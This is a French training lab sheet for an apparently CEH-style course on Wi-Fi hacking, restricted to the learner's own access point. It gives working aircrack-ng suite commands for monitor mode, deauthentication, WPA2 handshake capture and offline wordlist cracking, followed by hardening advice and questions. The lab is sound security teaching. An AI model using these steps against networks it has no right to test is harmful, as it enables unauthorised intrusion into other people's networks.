# Jour 16 : Hacking Wireless Networks

**Durée** : 2h30 · **Niveau** : Intermédiaire · **Module CEH 16**

## Objectifs
- Appliquer le Module 16 (`16. WiFi Hacking.pdf`) : WEP/WPA/WPA2/WPA3, handshake, attaques courantes.
- Capturer un handshake WPA2 et tenter de le casser avec une liste de mots, **sur ton propre point d'accès**.
- Comprendre pourquoi WPA3 corrige les faiblesses exploitées ici.

## Cadre strict
Ce TP ne s'exécute que sur **un point d'accès WiFi que tu possèdes** (ta box personnelle ou un routeur de test dédié). Attaquer un réseau WiFi qui ne t'appartient pas est un délit, même en simple écoute.

## Prérequis matériel
Une carte WiFi compatible mode moniteur et injection de paquets (la plupart des cartes USB Alfa/TP-Link conviennent ; le WiFi interne d'un PC portable passé en VM ne fonctionne généralement pas).

## Étapes
1. **Mode moniteur** :
   ```bash
   sudo airmon-ng check kill
   sudo airmon-ng start wlan0
   ```
2. **Repérer ton réseau** : `sudo airodump-ng wlan0mon` → note le BSSID et le canal de **ton propre** point d'accès.
3. **Capturer le handshake** :
   ```bash
   sudo airodump-ng -c <canal> --bssid <BSSID> -w capture wlan0mon
   ```
   Dans un autre terminal, force une déauthentification d'un appareil **que tu contrôles** pour accélérer la capture d'un nouveau handshake :
   ```bash
   sudo aireplay-ng -0 5 -a <BSSID> wlan0mon
   ```
4. **Vérifier le handshake** : `aircrack-ng capture-01.cap` doit annoncer `WPA handshake`.
5. **Cassage hors ligne** avec une liste de mots que tu connais (incluant ton vrai mot de passe pour valider la méthode) :
   ```bash
   aircrack-ng -w rockyou.txt -b <BSSID> capture-01.cap
   ```
6. **Désactive le mode moniteur** : `sudo airmon-ng stop wlan0mon` ; remets ta box WiFi en service normal.
7. **Durcissement** : vérifie que ton point d'accès utilise WPA2/WPA3 avec une phrase de passe longue (≥ 16 caractères aléatoires), désactive WPS.

## Questions
1. Pourquoi le handshake WPA2 (et non le trafic chiffré lui-même) est-il la cible de cette attaque ?
2. En quoi WPA3 (SAE) rend-il ce type de cassage hors ligne inefficace ?
3. Pourquoi désactiver WPS est-il recommandé indépendamment du choix WEP/WPA/WPA3 ?

## Livrable (rapport)
- Capture du handshake WPA2 obtenu (`aircrack-ng` confirmant `WPA handshake`).
- Résultat du cassage avec la liste de mots (temps pris, succès/échec).
- Capture de la configuration sécurisée appliquée ensuite sur ta box.
- Réponses aux 3 questions.
